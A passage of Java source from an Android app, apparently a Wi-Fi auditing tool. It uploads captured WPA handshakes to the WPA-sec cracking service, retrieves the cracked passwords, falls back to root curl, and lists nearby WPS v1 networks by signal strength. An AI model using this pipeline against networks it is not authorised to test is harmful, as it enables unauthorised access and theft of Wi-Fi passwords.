                } catch (IOException exception) {
                    state.statusLine = "No se pudo consultar WPA-sec: " + exception.getMessage();
                }
                runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        renderWpaSecState(state);
                    }
                });
            }
        }).start();
    }

    private void syncWpaSec() {
        final String key = getCurrentWpaSecKey();
        final CaptureSummary local = readLocalCaptureSummary();
        updateWpaSecCounters(local.records.size(), -1);
        if (!isValidWpaSecKey(key)) {
            Toast.makeText(this, "Guarda primero la key de WPA-sec.", Toast.LENGTH_LONG).show();
            return;
        }
        if (local.records.size() == 0) {
            Toast.makeText(this, "No hay hashes locales para subir.", Toast.LENGTH_LONG).show();
            return;
        }
        if (wpaSecStatusView != null) {
            wpaSecStatusView.setText("Comparando con WPA-sec...");
        }
        new Thread(new Runnable() {
            @Override
            public void run() {
                final WpaSecState state = new WpaSecState();
                state.localCount = local.records.size();
                int uploaded = 0;
                int skipped = 0;
                try {
                    Map<String, WpaSecRecord> remote = fetchWpaSecNetworks(key);
                    Set<String> remoteBssids = new HashSet<String>(remote.keySet());
                    for (CaptureRecord record : local.records.values()) {
                        if (record.bssid.length() == 0 || remoteBssids.contains(record.bssid)) {
                            continue;
                        }
                        File uploadFile = findUploadFile(record);
                        if (uploadFile == null) {
                            skipped++;
                            continue;
                        }
                        if (uploadWpaSecCapture(key, uploadFile)) {
                            uploaded++;
                            remoteBssids.add(record.bssid);
                        }
                    }
                    remote = fetchWpaSecNetworks(key);
                    mergeFoundsIntoRecords(fetchWpaSecFounds(key), remote);
                    state.records.putAll(remote);
                    state.statusLine = "NUEVAS REDES SUBIDAS: " + uploaded + (skipped > 0 ? " (" + skipped + " sin .pcap local)" : "");
                } catch (IOException exception) {
                    state.records.clear();
                    state.statusLine = "Sync WPA-sec fallo: " + exception.getMessage();
                }
                runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        renderWpaSecState(state);
                    }
                });
            }
        }).start();
    }

    private CaptureSummary readLocalCaptureSummary() {
        File sharedDir = getSharedWaveTracerDir();
        File potfile = sharedDir == null ? null : new File(sharedDir, "hashes.potfile");
        if (potfile == null || !potfile.exists()) {
            return new CaptureSummary();
        }
        return readCaptureSummary(potfile);
    }

    private Map<String, WpaSecRecord> fetchWpaSecNetworks(String key) throws IOException {
        Map<String, WpaSecRecord> records = new LinkedHashMap<String, WpaSecRecord>();
        for (int page = 1; page <= 50; page++) {
            String html = httpGet(WPA_SEC_URL + "/?my_nets&page=" + page, key);
            List<WpaSecRecord> pageRecords = parseWpaSecRows(html);
            if (pageRecords.size() == 0) {
                break;
            }
            int before = records.size();
            for (WpaSecRecord record : pageRecords) {
                records.put(record.bssid, record);
            }
            if (pageRecords.size() < 20 || records.size() == before) {
                break;
            }
        }
        return records;
    }

    private Map<String, String> fetchWpaSecFounds(String key) throws IOException {
        Map<String, String> founds = new LinkedHashMap<String, String>();
        String body = httpGet(WPA_SEC_URL + "/?api&dl=1", key);
        String[] lines = body.split("\\r?\\n");
        for (String line : lines) {
            String[] parts = line.split(":", 4);
            if (parts.length == 4) {
                String bssid = normalizeBssid(parts[0]);
                String password = parts[3].trim();
                if (bssid.length() == 12 && password.length() > 0) {
                    founds.put(bssid, password);
                }
            }
        }
        return founds;
    }

    private void mergeFoundsIntoRecords(Map<String, String> founds, Map<String, WpaSecRecord> records) {
        for (Map.Entry<String, String> entry : founds.entrySet()) {
            WpaSecRecord record = records.get(entry.getKey());
            if (record != null && entry.getValue().length() > 0) {
                record.status = "CRACKED";
                record.password = entry.getValue();
            }
        }
    }

    private List<WpaSecRecord> parseWpaSecRows(String html) {
        List<WpaSecRecord> records = new ArrayList<WpaSecRecord>();
        Matcher rowMatcher = Pattern.compile("(?is)<tr><td.*?</tr>").matcher(html);
        while (rowMatcher.find()) {
            String row = rowMatcher.group();
            List<String> cells = new ArrayList<String>();
            Matcher cellMatcher = Pattern.compile("(?is)<td[^>]*>(.*?)</td>").matcher(row);
            while (cellMatcher.find()) {
                cells.add(cellMatcher.group(1));
            }
            if (cells.size() < 6) {
                continue;
            }
            String bssid = normalizeBssid(stripTags(cells.get(1)));
            if (bssid.length() != 12) {
                continue;
            }
            String essid = htmlDecode(stripTags(cells.get(2))).trim();
            if (essid.length() == 0) {
                essid = "hidden_" + bssid;
            }
            String passHtml = cells.get(5);
            String password = htmlDecode(stripTags(passHtml)).trim();
            boolean pending = passHtml.toLowerCase(Locale.US).contains("<input");
            String status = (!pending && password.length() > 0) ? "CRACKED" : "PENDING";
            records.add(new WpaSecRecord(bssid, essid, status, password));
        }
        return records;
    }

    private boolean uploadWpaSecCapture(String key, File uploadFile) throws IOException {
        String boundary = "WaveTracer" + System.currentTimeMillis();
        IOException curlFailure = null;
        try {
            HttpResult result = curlUpload(key, uploadFile);
            return result.code >= 200 && result.code < 300 && !result.body.toLowerCase(Locale.US).contains("error");
        } catch (IOException exception) {
            curlFailure = exception;
        }
        try {
            return uploadWpaSecCaptureUrl(key, uploadFile, boundary);
        } catch (IOException exception) {
            if (!isRetryableWpaSecNetworkFailure(exception)) {
                throw exception;
            }
            try {
                HttpResult result = rawTlsUpload("/", key, uploadFile, boundary);
                return result.code >= 200 && result.code < 300 && !result.body.toLowerCase(Locale.US).contains("error");
            } catch (IOException rawException) {
                throw new IOException("curl: " + curlFailure.getMessage() + "; java: " + exception.getMessage() + "; raw: " + rawException.getMessage());
            }
        }
    }

    private boolean uploadWpaSecCaptureUrl(String key, File uploadFile, String boundary) throws IOException {
        HttpURLConnection connection = (HttpURLConnection) new URL(WPA_SEC_URL).openConnection();
        connection.setConnectTimeout(30000);
        connection.setReadTimeout(30000);
        connection.setDoOutput(true);
        connection.setRequestMethod("POST");
        connection.setRequestProperty("Cookie", "key=" + key);
        connection.setRequestProperty("User-Agent", "WaveTracer/1.2");
        connection.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

        OutputStream output = connection.getOutputStream();
        writeUtf8(output, "--" + boundary + "\r\n");
        writeUtf8(output, "Content-Disposition: form-data; name=\"file\"; filename=\"" + uploadFile.getName() + "\"\r\n");
        writeUtf8(output, "Content-Type: application/octet-stream\r\n\r\n");
        InputStream input = new FileInputStream(uploadFile);
        try {
            copyStream(input, output);
        } finally {
            closeQuietly(input);
        }
        writeUtf8(output, "\r\n--" + boundary + "--\r\n");
        output.close();

        int code = connection.getResponseCode();
        String response = readHttpResponse(connection);
        connection.disconnect();
        return code >= 200 && code < 300 && !response.toLowerCase(Locale.US).contains("error");
    }

    private File findUploadFile(CaptureRecord record) {
        File exportsDir = getExportsMirrorDir();
        if (exportsDir == null) {
            return null;
        }
        File networkDir = new File(exportsDir, safeName(record.essid));
        if (!networkDir.exists() || !networkDir.isDirectory()) {
            return null;
        }
        File exact = new File(networkDir, safeName(record.essid) + ".pcap");
        if (exact.exists() && exact.isFile() && exact.length() > 0) {
            return exact;
        }
        File[] files = networkDir.listFiles();
        if (files == null) {
            return null;
        }
        for (File file : files) {
            String name = file.getName().toLowerCase(Locale.US);
            if (file.isFile() && file.length() > 0 && (name.endsWith(".pcap") || name.endsWith(".pcapng"))) {
                return file;
            }
        }
        return null;
    }

    private String httpGet(String url, String key) throws IOException {
        IOException curlFailure = null;
        try {
            HttpResult result = curlGet(url, key);
            if (result.code < 200 || result.code >= 300) {
                throw new IOException("HTTP " + result.code);
            }
            return result.body;
        } catch (IOException exception) {
            curlFailure = exception;
        }
        try {
            return httpGetUrl(url, key);
        } catch (IOException exception) {
            if (!isRetryableWpaSecNetworkFailure(exception)) {
                throw exception;
            }
            try {
                HttpResult result = rawTlsGet(pathAndQuery(url), key);
                if (result.code < 200 || result.code >= 300) {
                    throw new IOException("HTTP " + result.code);
                }
                return result.body;
            } catch (IOException rawException) {
                throw new IOException("curl: " + curlFailure.getMessage() + "; java: " + exception.getMessage() + "; raw: " + rawException.getMessage());
            }
        }
    }

    private String httpGetUrl(String url, String key) throws IOException {
        HttpURLConnection connection = (HttpURLConnection) new URL(url).openConnection();
        connection.setConnectTimeout(20000);
        connection.setReadTimeout(20000);
        connection.setRequestProperty("Cookie", "key=" + key);
        connection.setRequestProperty("User-Agent", "WaveTracer/1.2");
        int code = connection.getResponseCode();
        String body = readHttpResponse(connection);
        connection.disconnect();
        if (code < 200 || code >= 300) {
            throw new IOException("HTTP " + code);
        }
        return body;
    }

    private boolean isRetryableWpaSecNetworkFailure(IOException exception) {
        if (exception instanceof UnknownHostException || exception instanceof ConnectException) {
            return true;
        }
        Throwable cause = exception.getCause();
        while (cause != null) {
            if (cause instanceof UnknownHostException || cause instanceof ConnectException) {
                return true;
            }
            cause = cause.getCause();
        }
        String message = exception.getMessage();
        return message != null
                && (message.contains("Unable to resolve host")
                || message.contains("No address associated with hostname")
                || message.contains("ECONNREFUSED")
                || message.contains("Connection refused")
                || message.contains("socket failed"));
    }

    private String pathAndQuery(String url) throws IOException {
        URL parsed = new URL(url);
        String file = parsed.getFile();
        return file == null || file.length() == 0 ? "/" : file;
    }

    private HttpResult curlGet(String url, String key) throws IOException {
        List<String> args = new ArrayList<String>();
        args.add("/system/bin/curl");
        args.add("-L");
        args.add("-sS");
        args.add("--connect-timeout");
        args.add("20");
        args.add("--max-time");
        args.add("60");
        args.add("-H");
        args.add("Cookie: key=" + key);
        args.add("-A");
        args.add("WaveTracer/1.2");
        args.add("-w");
        args.add("\nWT_HTTP_CODE:%{http_code}");
        args.add(url);
        return runCurl(args);
    }

    private HttpResult curlUpload(String key, File uploadFile) throws IOException {
        List<String> args = new ArrayList<String>();
        args.add("/system/bin/curl");
        args.add("-L");
        args.add("-sS");
        args.add("--connect-timeout");
        args.add("30");
        args.add("--max-time");
        args.add("180");
        args.add("-H");
        args.add("Cookie: key=" + key);
        args.add("-A");
        args.add("WaveTracer/1.2");
        args.add("-F");
        args.add("file=@" + uploadFile.getAbsolutePath());
        args.add("-w");
        args.add("\nWT_HTTP_CODE:%{http_code}");
        args.add(WPA_SEC_URL);
        return runCurl(args);
    }

    private HttpResult runCurl(List<String> args) throws IOException {
        try {
            return runCurlProcess(args);
        } catch (IOException appException) {
            List<String> rootArgs = new ArrayList<String>();
            rootArgs.add("su");
            rootArgs.add("root");
            rootArgs.add("-c");
            rootArgs.add(shellJoin(args));
            try {
                return runCurlProcess(rootArgs);
            } catch (IOException rootException) {
                throw new IOException("curl app: " + appException.getMessage() + "; curl root: " + rootException.getMessage());
            }
        }
    }

    private HttpResult runCurlProcess(List<String> args) throws IOException {
        Process process = null;
        try {
            process = new ProcessBuilder(args)
                    .redirectErrorStream(true)
                    .start();
            ByteArrayOutputStream output = new ByteArrayOutputStream();
            copyStream(process.getInputStream(), output);
            int exit = process.waitFor();
            String raw = output.toString("UTF-8");
            int marker = raw.lastIndexOf("WT_HTTP_CODE:");
            if (marker < 0) {
                throw new IOException("curl sin codigo HTTP: " + raw.trim());
            }
            String body = raw.substring(0, marker);
            String codeText = raw.substring(marker + "WT_HTTP_CODE:".length()).trim();
            int newline = codeText.indexOf('\n');
            if (newline >= 0) {
                codeText = codeText.substring(0, newline).trim();
            }
            int code = Integer.parseInt(codeText);
            if (exit != 0) {
                throw new IOException("curl exit " + exit + ": " + body.trim());
            }
            return new HttpResult(code, body);
        } catch (InterruptedException exception) {
            Thread.currentThread().interrupt();
            throw new IOException("curl interrumpido", exception);
        } catch (NumberFormatException exception) {
            throw new IOException("curl codigo HTTP invalido", exception);
        } finally {
            if (process != null) {
                process.destroy();
            }
        }
    }

    private String shellJoin(List<String> args) {
        StringBuilder builder = new StringBuilder();
        for (String arg : args) {
            if (builder.length() > 0) {
                builder.append(' ');
            }
            builder.append(shellQuote(arg));
        }
        return builder.toString();
    }

    private HttpResult rawTlsGet(String path, String key) throws IOException {
        String request = "GET " + path + " HTTP/1.1\r\n"
                + "Host: " + WPA_SEC_HOST + "\r\n"
                + "User-Agent: WaveTracer/1.2\r\n"
                + "Cookie: key=" + key + "\r\n"
                + "Accept: */*\r\n"
                + "Connection: close\r\n\r\n";
        return rawTlsRequest(request.getBytes(StandardCharsets.UTF_8), null, null);
    }

    private HttpResult rawTlsUpload(String path, String key, File uploadFile, String boundary) throws IOException {
        String header = "--" + boundary + "\r\n"
                + "Content-Disposition: form-data; name=\"file\"; filename=\"" + uploadFile.getName() + "\"\r\n"
                + "Content-Type: application/octet-stream\r\n\r\n";
        String footer = "\r\n--" + boundary + "--\r\n";
        byte[] headerBytes = header.getBytes(StandardCharsets.UTF_8);
        byte[] footerBytes = footer.getBytes(StandardCharsets.UTF_8);
        long contentLength = headerBytes.length + uploadFile.length() + footerBytes.length;
        String request = "POST " + path + " HTTP/1.1\r\n"
                + "Host: " + WPA_SEC_HOST + "\r\n"
                + "User-Agent: WaveTracer/1.2\r\n"
                + "Cookie: key=" + key + "\r\n"
                + "Content-Type: multipart/form-data; boundary=" + boundary + "\r\n"
                + "Content-Length: " + contentLength + "\r\n"
                + "Connection: close\r\n\r\n";
        return rawTlsRequest(request.getBytes(StandardCharsets.UTF_8), uploadFile, new byte[][] {headerBytes, footerBytes});
    }

    private HttpResult rawTlsRequest(byte[] requestBytes, File uploadFile, byte[][] uploadParts) throws IOException {
        IOException lastException = null;
        for (String ip : WPA_SEC_IP_FALLBACKS) {
            SSLSocket socket = null;
            try {
                socket = openWpaSecSocket(ip);
                OutputStream output = socket.getOutputStream();
                output.write(requestBytes);
                if (uploadFile != null && uploadParts != null && uploadParts.length == 2) {
                    output.write(uploadParts[0]);
                    InputStream input = new FileInputStream(uploadFile);
                    try {
                        copyStream(input, output);
                    } finally {
                        closeQuietly(input);
                    }
                    output.write(uploadParts[1]);
                }
                output.flush();
                return parseRawHttpResponse(socket.getInputStream());
            } catch (IOException exception) {
                lastException = exception;
            } finally {
                if (socket != null) {
                    try {
                        socket.close();
                    } catch (IOException ignored) {
                    }
                }
            }
        }
        throw lastException == null ? new IOException("WPA-sec DNS fallback failed") : lastException;
    }

    private SSLSocket openWpaSecSocket(String ip) throws IOException {
        SSLSocket socket = (SSLSocket) SSLSocketFactory.getDefault().createSocket(ip, WPA_SEC_PORT);
        socket.setSoTimeout(30000);
        SSLParameters parameters = socket.getSSLParameters();
        List<SNIServerName> serverNames = Arrays.<SNIServerName>asList(new SNIHostName(WPA_SEC_HOST));
        parameters.setServerNames(serverNames);
        socket.setSSLParameters(parameters);
        socket.startHandshake();
        SSLSession session = socket.getSession();
        HostnameVerifier verifier = HttpsURLConnection.getDefaultHostnameVerifier();
        if (!verifier.verify(WPA_SEC_HOST, session)) {
            throw new SSLHandshakeException("WPA-sec TLS hostname verification failed");
        }
        return socket;
    }

    private HttpResult parseRawHttpResponse(InputStream input) throws IOException {
        ByteArrayOutputStream buffer = new ByteArrayOutputStream();
        copyStream(input, buffer);
        byte[] response = buffer.toByteArray();
        int split = findHeaderEnd(response);
        if (split < 0) {
            throw new IOException("WPA-sec response without HTTP headers");
        }
        String headers = new String(response, 0, split, StandardCharsets.ISO_8859_1);
        int bodyStart = split + 4;
        byte[] body = new byte[Math.max(0, response.length - bodyStart)];
        if (body.length > 0) {
            System.arraycopy(response, bodyStart, body, 0, body.length);
        }
        int code = parseStatusCode(headers);
        String lowerHeaders = headers.toLowerCase(Locale.US);
        if (lowerHeaders.contains("transfer-encoding: chunked")) {
            body = decodeChunkedBody(body);
        }
        if (lowerHeaders.contains("content-encoding: gzip")) {
            body = gunzip(body);
        }
        return new HttpResult(code, new String(body, StandardCharsets.UTF_8));
    }

    private int findHeaderEnd(byte[] response) {
        for (int i = 0; i <= response.length - 4; i++) {
            if (response[i] == '\r' && response[i + 1] == '\n' && response[i + 2] == '\r' && response[i + 3] == '\n') {
                return i;
            }
        }
        return -1;
    }

    private int parseStatusCode(String headers) throws IOException {
        Matcher matcher = Pattern.compile("(?m)^HTTP/\\d(?:\\.\\d)?\\s+(\\d{3})").matcher(headers);
        if (!matcher.find()) {
            throw new IOException("WPA-sec response without status code");
        }
        return Integer.parseInt(matcher.group(1));
    }

    private byte[] decodeChunkedBody(byte[] chunked) throws IOException {
        ByteArrayOutputStream decoded = new ByteArrayOutputStream();
        int index = 0;
        while (index < chunked.length) {
            int lineEnd = findCrlf(chunked, index);
            if (lineEnd < 0) {
                break;
            }
            String sizeLine = new String(chunked, index, lineEnd - index, StandardCharsets.ISO_8859_1).trim();
            int semicolon = sizeLine.indexOf(';');
            if (semicolon >= 0) {
                sizeLine = sizeLine.substring(0, semicolon);
            }
            int size;
            try {
                size = Integer.parseInt(sizeLine, 16);
            } catch (NumberFormatException exception) {
                throw new IOException("Bad chunk size", exception);
            }
            index = lineEnd + 2;
            if (size == 0) {
                break;
            }
            if (index + size > chunked.length) {
                throw new IOException("Truncated chunked response");
            }
            decoded.write(chunked, index, size);
            index += size + 2;
        }
        return decoded.toByteArray();
    }

    private int findCrlf(byte[] data, int start) {
        for (int i = start; i <= data.length - 2; i++) {
            if (data[i] == '\r' && data[i + 1] == '\n') {
                return i;
            }
        }
        return -1;
    }

    private byte[] gunzip(byte[] compressed) throws IOException {
        GZIPInputStream gzip = new GZIPInputStream(new java.io.ByteArrayInputStream(compressed));
        try {
            ByteArrayOutputStream output = new ByteArrayOutputStream();
            copyStream(gzip, output);
            return output.toByteArray();
        } finally {
            closeQuietly(gzip);
        }
    }

    private String readHttpResponse(HttpURLConnection connection) throws IOException {
        InputStream input = null;
        try {
            input = connection.getResponseCode() >= 400 ? connection.getErrorStream() : connection.getInputStream();
            if (input == null) {
                return "";
            }
            ByteArrayOutputStream buffer = new ByteArrayOutputStream();
            copyStream(input, buffer);
            return buffer.toString("UTF-8");
        } finally {
            closeQuietly(input);
        }
    }

    private void writeUtf8(OutputStream output, String value) throws IOException {
        output.write(value.getBytes("UTF-8"));
    }

    private void renderWpaSecState(WpaSecState state) {
        updateWpaSecCounters(state.localCount, state.records.size());
        updateWpaSecStatusCounters(state);
        if (wpaSecStatusView != null) {
            wpaSecStatusView.setText(state.statusLine);
        }
        if (wpaSecResultsList == null) {
            return;
        }
        wpaSecResultsList.removeAllViews();
        if (state.records.size() == 0) {
            showWpaSecMessage("No hay redes subidas para esta key.");
            return;
        }
        for (WpaSecRecord record : state.records.values()) {
            LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            params.setMargins(0, 0, 0, dp(8));
            wpaSecResultsList.addView(wpaSecRow(record), params);
        }
    }

    private void updateWpaSecCounters(int local, int remote) {
        if (wpaSecLocalCounterView != null) {
            wpaSecLocalCounterView.setText("Local\n" + Math.max(0, local));
        }
        if (wpaSecRemoteCounterView != null && remote >= 0) {
            wpaSecRemoteCounterView.setText("Subidas\n" + remote);
        }
    }

    private void updateWpaSecStatusCounters(WpaSecState state) {
        int pending = 0;
        int cracked = 0;
        for (WpaSecRecord record : state.records.values()) {
            if ("CRACKED".equals(record.status)) {
                cracked++;
            } else {
                pending++;
            }
        }
        if (wpaSecPendingCounterView != null) {
            wpaSecPendingCounterView.setText("Pendiente\n" + pending);
        }
        if (wpaSecCrackedCounterView != null) {
            wpaSecCrackedCounterView.setText("Crackeadas\n" + cracked);
        }
    }

    private View wpaSecRow(final WpaSecRecord record) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(dp(12), dp(10), dp(10), dp(10));
        row.setBackground(roundedBackground(Color.WHITE, Color.rgb(216, 224, 234), 8));

        LinearLayout textGroup = new LinearLayout(this);
        textGroup.setOrientation(LinearLayout.VERTICAL);

        TextView essid = new TextView(this);
        essid.setText(record.essid);
        essid.setTextSize(16);
        essid.setTextColor(Color.rgb(22, 28, 38));
        essid.setTypeface(Typeface.DEFAULT, Typeface.BOLD);
        essid.setMaxLines(2);
        textGroup.addView(essid, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));

        String label = "CRACKED".equals(record.status) ? "crackeada" : "pendiente";
        textGroup.addView(body(label), new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        row.addView(textGroup, new LinearLayout.LayoutParams(
                0,
                LinearLayout.LayoutParams.WRAP_CONTENT,
                1));

        final boolean cracked = "CRACKED".equals(record.status);
        WpaSecStatusIcon icon = new WpaSecStatusIcon(this, cracked);
        icon.setContentDescription(cracked ? "Crackeada" : "Pendiente");
        icon.setPadding(dp(10), dp(8), dp(10), dp(8));
        icon.setBackground(roundedBackground(
                cracked ? Color.rgb(219, 246, 235) : Color.rgb(226, 237, 255),
                Color.TRANSPARENT,
                8));
        if (cracked) {
            icon.setOnClickListener(new View.OnClickListener() {
                @Override
                public void onClick(View view) {
                    showPasswordDialog(record);
                }
            });
        }
        row.addView(icon, new LinearLayout.LayoutParams(
                dp(54),
                dp(54)));
        return row;
    }

    private void showPasswordDialog(WpaSecRecord record) {
        new AlertDialog.Builder(this)
                .setTitle(record.essid)
                .setMessage(record.password.length() == 0 ? "Password no disponible." : record.password)
                .setPositiveButton("Cerrar", null)
                .show();
    }

    private void showWpaSecMessage(String message) {
        if (wpaSecResultsList == null) {
            return;
        }
        wpaSecResultsList.removeAllViews();
        wpaSecResultsList.addView(captureMessage(message), new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
    }

    private void loadWpsScanResults() {
        File sharedDir = getSharedWaveTracerDir();
        File csv = sharedDir == null ? null : new File(new File(sharedDir, "state"), "wps_scan.csv");
        if (csv == null || !csv.exists()) {
            if (wpsStatusView != null) {
                wpsStatusView.setText("Sin inventario WPS local.");
            }
            showWpsMessage("Pulsa Escanear para generar wps_scan.csv.");
            return;
        }
        List<WpsNetworkRecord> records = readWpsScanRecords(csv);
        renderWpsScanRecords(records);
    }

    private List<WpsNetworkRecord> readWpsScanRecords(File csv) {
        List<WpsNetworkRecord> records = new ArrayList<WpsNetworkRecord>();
        BufferedReader reader = null;
        try {
            reader = new BufferedReader(new FileReader(csv));
            String line;
            boolean first = true;
            Map<String, Integer> indexes = new LinkedHashMap<String, Integer>();
            while ((line = reader.readLine()) != null) {
                if (first) {
                    first = false;
                    String[] header = parseCsvLine(line);
                    for (int i = 0; i < header.length; i++) {
                        indexes.put(header[i].trim().toLowerCase(Locale.US), Integer.valueOf(i));
                    }
                    continue;
                }
                String[] values = parseCsvLine(line);
                if (values.length < 2) {
                    continue;
                }
                records.add(new WpsNetworkRecord(
                        csvValue(values, indexes, "essid", 0),
                        csvValue(values, indexes, "bssid", 1),
                        csvValue(values, indexes, "signal", 2),
                        csvValue(values, indexes, "channel", 3),
                        csvValue(values, indexes, "wps_version", 4),
                        csvValue(values, indexes, "manufacturer", 5),
                        csvValue(values, indexes, "seen_at", 6)));
            }
        } catch (IOException ignored) {
        } finally {
            if (reader != null) {
                try {
                    reader.close();
                } catch (IOException ignored) {
                }
            }
        }
        return records;
    }

    private void renderWpsScanRecords(List<WpsNetworkRecord> source) {
        List<WpsNetworkRecord> records = new ArrayList<WpsNetworkRecord>();
        boolean onlyWps = wpsOnlyCheck == null || wpsOnlyCheck.isChecked();
        boolean onlyV1 = wpsV1Check != null && wpsV1Check.isChecked();
        for (WpsNetworkRecord record : source) {
            if (onlyWps && !record.hasWps()) {
                continue;
            }
            if (onlyV1 && !record.isWpsV1()) {
                continue;
            }
            records.add(record);
        }
        final int direction = wpsStrongFirstCheck == null || wpsStrongFirstCheck.isChecked() ? -1 : 1;
        Collections.sort(records, new Comparator<WpsNetworkRecord>() {
            @Override
            public int compare(WpsNetworkRecord left, WpsNetworkRecord right) {
                return direction * Float.compare(left.signalValue(), right.signalValue());
            }
        });
        if (wpsStatusView != null) {
            wpsStatusView.setText(records.size() + " redes visibles" + (source.size() != records.size() ? " (" + source.size() + " totales)" : "") + ".");
        }
        if (wpsResultsList == null) {
            return;
        }
        wpsResultsList.removeAllViews();
        if (records.size() == 0) {
            showWpsMessage("No hay redes que coincidan con los filtros.");
            return;
        }
        for (WpsNetworkRecord record : records) {
            LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            params.setMargins(0, 0, 0, dp(8));
            wpsResultsList.addView(wpsRow(record), params);
        }
    }

    private List<WpsNetworkRecord> parseIwScanOutput(String output) {
        List<WpsNetworkRecord> records = new ArrayList<WpsNetworkRecord>();
        MutableWpsRecord current = null;
        boolean inWps = false;
        String seenAt = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date());
        String[] lines = output == null ? new String[0] : output.split("\\r?\\n");
        Pattern bssPattern = Pattern.compile("^BSS\\s+([0-9A-Fa-f:]{17})");
        for (String rawLine : lines) {
            String line = rawLine == null ? "" : rawLine.trim();
            Matcher bss = bssPattern.matcher(line);
            if (bss.find()) {
                if (current != null) {
                    records.add(current.toRecord(seenAt, lookupOuiVendor(current.bssid)));
                }
                current = new MutableWpsRecord();
                current.bssid = bss.group(1).toLowerCase(Locale.US);
                inWps = false;
                continue;
            }
            if (current == null || line.length() == 0) {
                continue;
            }
            if (line.startsWith("SSID:")) {
                current.essid = cleanIwSsid(line.substring("SSID:".length()).trim(), current.bssid);
            } else if (line.startsWith("freq:")) {
                current.freq = afterColon(line);
                if (current.channel.length() == 0) {
                    current.channel = channelFromFrequency(current.freq);
                }
            } else if (line.startsWith("signal:")) {
                Matcher signal = Pattern.compile("(-?\\d+(?:\\.\\d+)?)").matcher(line);
                if (signal.find()) {
                    current.signal = signal.group(1);
                }
            } else if (line.startsWith("DS Parameter set:")) {
                Matcher channel = Pattern.compile("channel\\s+(\\d+)").matcher(line);
                if (channel.find()) {
                    current.channel = channel.group(1);
                }
            } else if (line.startsWith("* primary channel:")) {
                Matcher channel = Pattern.compile("(\\d+)").matcher(line);
                if (channel.find()) {
                    current.channel = channel.group(1);
                }
            } else if (line.startsWith("WPS:")) {
                inWps = true;
                current.hasWps = true;
                String inlineVersion = valueAfterKey(line, "Version:");
                if (inlineVersion.length() > 0) {
                    current.wpsVersion = inlineVersion;
                }
            } else if (!line.startsWith("*") && line.indexOf(':') > 0 && !line.startsWith("Version2:")) {
                inWps = false;
            }
            if (inWps) {
                String version = valueAfterKey(line, "Version:");
                String version2 = valueAfterKey(line, "Version2:");
                String manufacturer = valueAfterKey(line, "Manufacturer:");
                String model = valueAfterKey(line, "Model:");
                String modelNumber = valueAfterKey(line, "Model Number:");
                if (version.length() > 0) {
                    current.wpsVersion = version;
                }
                if (version2.length() > 0) {
                    current.wpsVersion2 = version2;
                }
                if (manufacturer.length() > 0) {
                    current.manufacturer = manufacturer;
                }
                if (model.length() > 0 && current.model.length() == 0) {
                    current.model = model;
                }
                if (modelNumber.length() > 0 && current.model.length() == 0) {
                    current.model = modelNumber;
                }
            }
        }
        if (current != null) {
            records.add(current.toRecord(seenAt, lookupOuiVendor(current.bssid)));
        }
        return records;
    }

    private void writeWpsScanRecords(List<WpsNetworkRecord> records) {
        File sharedDir = getSharedWaveTracerDir();
        if (sharedDir == null) {
            return;
        }
        File state = new File(sharedDir, "state");
        if (!state.exists()) {
            state.mkdirs();
        }
        File csv = new File(state, "wps_scan.csv");
        FileWriter writer = null;
        try {
            writer = new FileWriter(csv, false);
            writer.write("essid,bssid,signal,channel,wps_version,manufacturer,seen_at\n");
            for (WpsNetworkRecord record : records) {
                writer.write(csvEscape(record.essid));
                writer.write(',');
                writer.write(csvEscape(record.bssid));
                writer.write(',');
                writer.write(csvEscape(record.signal));
                writer.write(',');
                writer.write(csvEscape(record.channel));
                writer.write(',');
                writer.write(csvEscape(record.wpsVersion));
                writer.write(',');
                writer.write(csvEscape(record.manufacturer));
                writer.write(',');
                writer.write(csvEscape(record.seenAt));
                writer.write('\n');
            }
        } catch (IOException ignored) {
        } finally {
            if (writer != null) {
                try {
                    writer.close();
                } catch (IOException ignored) {
                }
            }
        }
    }

    private String csvEscape(String value) {
        String text = value == null ? "" : value;
        if (text.indexOf(',') >= 0 || text.indexOf('"') >= 0 || text.indexOf('\n') >= 0 || text.indexOf('\r') >= 0) {
            return "\"" + text.replace("\"", "\"\"") + "\"";
        }
        return text;
    }

    private String afterColon(String line) {
        int index = line.indexOf(':');
        return index >= 0 ? line.substring(index + 1).trim() : "";
    }

    private String valueAfterKey(String line, String key) {
        int index = line.indexOf(key);
        if (index < 0) {
            return "";
        }
        return line.substring(index + key.length()).trim();
    }

    private String cleanIwSsid(String value, String bssid) {
        if (value == null || value.length() == 0 || value.indexOf("\\x00") >= 0) {
            return "hidden_" + normalizeBssid(bssid);
        }
        return value;
    }

    private String channelFromFrequency(String freqText) {
        try {
            int freq = Math.round(Float.parseFloat(freqText));
            if (freq == 2484) {
                return "14";
            }
            if (freq >= 2412 && freq <= 2472) {
                return String.valueOf((freq - 2407) / 5);
            }
            if (freq >= 4910 && freq <= 4980) {
                return String.valueOf((freq - 4000) / 5);
            }
            if (freq >= 5000 && freq <= 5900) {
                return String.valueOf((freq - 5000) / 5);
            }
        } catch (Exception ignored) {
        }
        return "NA";
    }

    private void showWpsMessage(String message) {
        if (wpsResultsList == null) {
            return;
        }
        wpsResultsList.removeAllViews();
        wpsResultsList.addView(captureMessage(message), new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
    }

    private View wpsRow(final WpsNetworkRecord record) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
